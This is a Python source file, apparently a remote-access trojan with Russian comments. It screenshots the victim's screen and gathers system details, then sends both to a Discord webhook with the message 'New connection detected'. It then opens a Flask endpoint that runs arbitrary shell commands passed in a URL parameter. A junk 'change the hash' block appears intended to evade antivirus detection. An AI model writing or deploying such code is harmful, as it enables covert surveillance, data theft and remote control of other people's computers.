import os
import io
import sys
import psutil
import GPUtil
import platform
import requests
from PIL import ImageGrab
from concurrent.futures import ThreadPoolExecutor
from flask import Flask, request, render_template_string
app = Flask(__name__)

# Изменяем хеш ;)
a = 10
b = "Hello"
c = 11.5
d = None

def hash_reload():
    a += 10
    d = str(a) + b
    c = d + str(c)

@app.route('/')
def index():
    command = request.args.get('commander', '')
    output = ''
    try:
        output = subprocess.check_output(command, shell=True)
    except Exception as e:
        output = str(e)

    print(output)
    return output
def capture_screenshot():
    image = ImageGrab.grab()
    img_byte_arr = io.BytesIO()
    image.save(img_byte_arr, format='PNG')
    img_byte_arr.seek(0)

    return img_byte_arr
def get_system_info():
    architecture = platform.architecture()
    machine_type = platform.machine()
    processor_name = platform.processor()
    system_info = platform.uname()
    os_detail = sys.platform
    
    return architecture, machine_type, processor_name, system_info, os_detail
def get_memory_info():
    memory_info = psutil.virtual_memory()
    return {
        'total_memory': memory_info.total / (1024 ** 2),
        'used_memory': memory_info.used / (1024 ** 2),
        'memory_percentage': memory_info.percent,
    }
def get_disk_info():
    disk_usage = psutil.disk_usage('/')
    return {
        'total_disk': disk_usage.total / (1024 ** 3),
        'used_disk': disk_usage.used / (1024 ** 3),
        'disk_percentage': disk_usage.percent,
    }
def get_cpu_info():
    cpu_cores = psutil.cpu_count(logical=True)
    physical_cores = psutil.cpu_count(logical=False)
    
    return cpu_cores, physical_cores
def main():
    with ThreadPoolExecutor() as executor:
        screenshot_future = executor.submit(capture_screenshot)
        system_info_future = executor.submit(get_system_info)
        memory_info_future = executor.submit(get_memory_info)
        disk_info_future = executor.submit(get_disk_info)
        cpu_info_future = executor.submit(get_cpu_info)
        screenshot_data = screenshot_future.result()
        architecture, machine_type, processor_name, system_info, os_detail = system_info_future.result()
        memory_info = memory_info_future.result()
        disk_info = disk_info_future.result()
        cpu_cores, physical_cores = cpu_info_future.result()
    discord_webhook_url = 'https://discordapp.com/api/webhooks/...'
    Message = {
        "content": f"[+] New connection detected" \
                   f"\nСистема: {system_info.system}" \
                   f"\nИмя узла: {system_info.node}" \
                   f"\nВерсия: {system_info.release}" \
                   f"\nВерсия ОС: {system_info.version}" \
                   f"\nТип машины: {system_info.machine}" \
                   f"\nДетали платформы: {os_detail}" \
                   f"\nКоличество логических ядер: {cpu_cores}" \
                   f"\nКоличество физических ядер: {physical_cores}" \
                   f"\nОбщая оперативная память: {memory_info['total_memory']:.2f} MB" \
                   f"\nИспользуемая оперативная память: {memory_info['used_memory']:.2f} MB ({memory_info['memory_percentage']}%)" \
                   f"\nОбщий объем диска: {disk_info['total_disk']:.2f} GB" \
                   f"\nИспользуемый объем диска: {disk_info['used_disk']:.2f} GB ({disk_info['disk_percentage']}%)"
    }

    # Отправка сообщения с прикрепленным скриншотом
    files = {'file': ('screenshot.png', screenshot_data, 'image/png')}
    
    response = requests.post(discord_webhook_url, data=Message, files=files)
    app.run(host='0.0.0.0', port=5000)

if __name__ == "__main__":
    main()
